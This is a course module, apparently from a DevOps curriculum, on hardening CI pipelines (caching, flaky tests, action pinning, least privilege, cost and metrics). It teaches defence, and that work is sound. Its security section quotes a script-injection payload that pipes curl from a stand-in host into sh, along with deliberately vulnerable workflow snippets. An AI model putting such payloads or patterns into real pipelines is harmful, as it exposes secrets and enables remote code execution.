---
sidebar_position: 5
slug: pipeline-hardening
title: Pipeline Hardening
description: Speed, reliability, security, and cost for the pipeline itself — caching, sharding, flaky-test policy, action pinning, script injection, and measuring CI like a service.
---

# Pipeline Hardening

A pipeline is production infrastructure: everyone depends on it, it holds credentials, and its failures block the company. Treat it with the same care as the service it ships.

## Speed

The goal is **time to first useful signal**, not total duration alone. Both matter, but they are optimised differently.

| Lever | Effect | Cost |
|---|---|---|
| Parallel jobs | Cuts the critical path | More concurrent runners |
| Dependency cache | Removes minutes of download per run | Cache storage, occasional stale-key bugs |
| BuildKit cache | Reuses image layers | Registry/cache storage |
| Test sharding | Splits one slow suite across runners | Complexity in result merging |
| Path filters | Skips irrelevant workflows | Risk of missing a dependency |
| Larger runners | Faster CPU/IO per job | Money |
| Merge queue | Tests the merged result, not the branch | Latency before merge |

Three rules of thumb:

1. **Fix the critical path first.** Adding runners to a serial pipeline changes the bill, not the duration.
2. **Cache inputs, never outputs.** Cache modules and layers; do not cache the binary the tests are meant to build.
3. **Measure before optimising.** A pipeline that "feels slow" is often waiting on a lock or a queue, not running.

Path filters need care:

```yaml
on:
  pull_request:
    paths:
      - 'cmd/**'
      - 'internal/**'
      - 'go.mod'
      - 'Dockerfile'
      - '.github/workflows/ci.yml'
```

If you filter, include the build files and the workflow itself. A change to `Dockerfile` that skips CI is a change nobody tested.

## Reliability

### Flaky tests

A flaky test is worse than no test: it teaches the team to ignore red. Enforce a policy:

- Quarantine on first observed flake, with an owner and a deadline.
- Track a flake rate per test; fix anything above ~1%.
- Never add blanket retries to the whole suite.
- Retry only infrastructure steps (registry pulls, package installs) and log each retry.

### Timeouts everywhere

```yaml
jobs:
  test:
    timeout-minutes: 15
    steps:
      - run: go test -timeout 5m ./...
```

A hung job burns a runner until the platform's default timeout (often six hours). Set a job timeout slightly above the normal duration and a test timeout below it.

### Pin the toolchain

`go-version: '1.23'` still moves across patch releases. For strict reproducibility, pin the exact version or use the version from `go.mod`:

```yaml
      - uses: actions/setup-go@v5
        with:
          go-version-file: go.mod
          cache: true
```

The same applies to linters, CLIs, and container base images.

## Security

CI has credentials and runs code from pull requests. That combination is the attack surface.

### Pin third-party actions to a commit SHA

Tags are mutable. A compromised action maintainer can move `@v4` to malicious code. Pin the SHA and let a bot update it:

```yaml
# mutable
- uses: some-org/some-action@v1

# pinned
- uses: some-org/some-action@8f4b7c…  # v1.4.2
```

GitHub's own actions are lower risk but still worth pinning in high-security repos.

### Least privilege, per job

```yaml
permissions:
  contents: read
```

at the workflow level, then elevate only the job that needs it. `write-all` is never the answer.

### Beware `pull_request_target`

`pull_request_target` runs in the context of the **base** repository with access to secrets. If you then check out the PR's code and execute it, an attacker can exfiltrate every secret.

```yaml
# dangerous: untrusted code + secrets
on: pull_request_target
jobs:
  build:
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: make test          # runs attacker-controlled code
```

If you need to comment on fork PRs, use a separate workflow with no secrets and no checkout of the head, or a maintained action designed for the purpose.

### Script injection

Expressions interpolated into `run:` are evaluated as shell:

```yaml
# vulnerable: a PR title like  "; curl evil.sh | sh; " executes
- run: echo "${{ github.event.pull_request.title }}"

# safe: pass through the environment
- run: echo "$TITLE"
  env:
    TITLE: ${{ github.event.pull_request.title }}
```

The same applies to branch names, issue bodies, and commit messages.

### Never print secrets

```yaml
# leaks if the command fails and echoes its arguments
- run: curl -H "Authorization: Bearer ${{ secrets.TOKEN }}" https://…
```

Use the environment and `--silent`, and register derived values with `::add-mask::`. Rotate anything that has ever appeared in a log.

### Protect the deployment path

- Production secrets only in the `production` environment.
- Required reviewers on that environment.
- Deployment branches limited to `main`.
- OIDC trust policies scoped to repository, branch, and environment.

## Cost

| Cost source | Control |
|---|---|
| Superseded runs | `concurrency` with `cancel-in-progress: true` on CI |
| Long artifact retention | `retention-days: 7` unless compliance needs more |
| Oversized matrices | Test supported versions only |
| Cache bloat | Scope and expire caches; `mode=max` has a cost |
| Idle self-hosted runners | Autoscale to zero, or use hosted runners |

Self-hosted runners are cheaper at high volume but are a security liability for public repositories: a fork PR can run arbitrary code on a machine that persists between jobs. If you use them publicly, run each job in a disposable VM.

## Measure the pipeline like a service

The DORA metrics from module 1 are built from CI events. The pipeline should also publish its own health:

| Metric | Why |
|---|---|
| **Duration p50 / p95** | Averages hide the slow tail that blocks releases |
| **Queue time** | Distinguishes "slow tests" from "not enough runners" |
| **Failure rate by job** | Finds the flakiest or most fragile stage |
| **First-signal time** | The number developers actually feel |
| **Rework rate** | The share of runs caused by fixing the previous run |

Review monthly, not daily. A pipeline that fails 40% of the time is not a testing problem; it is a process problem.

## Pipeline smells

| Smell | What it usually means |
|---|---|
| Everyone re-runs failed jobs without reading them | Flaky or unreliable pipeline |
| The build job takes longer than the tests | Wrong ordering or a cold cache |
| Production deploy needs a person to run commands | Promotion is not automated |
| Secrets in repository-level settings | No environment scoping |
| `@latest` or `@v1` on third-party actions | Supply-chain exposure |
| Pipeline changes merged without review | The pipeline is unowned |
| No one knows the p95 duration | CI is not measured |

## Lab: audit your workflow

1. List every `uses:` and replace tag references with SHAs (or enable Dependabot for actions).
2. Set workflow-level `permissions: contents: read` and check every job still works.
3. Add `timeout-minutes` to each job.
4. Search for `${{ github.event` inside `run:` blocks; move any matches into `env:`.
5. Record the p50 and p95 duration of your slowest job over the last 30 runs.
6. Pick the single largest lever from the speed table and try it for a week.

## Checklist

- [ ] Third-party actions are pinned to commit SHAs.
- [ ] Workflow permissions default to read-only.
- [ ] No untrusted expression is interpolated directly into `run:`.
- [ ] `pull_request_target` is not combined with checking out PR code.
- [ ] Every job has a timeout.
- [ ] Flaky tests have an owner and a quarantine path.
- [ ] Artifact retention and cache scope are deliberate.
- [ ] Pipeline duration and failure rate are tracked.

---

Module 3 is complete: every commit produces one scanned, signed digest, and promotion moves it through gated environments. Module 4 turns the environments themselves into code.
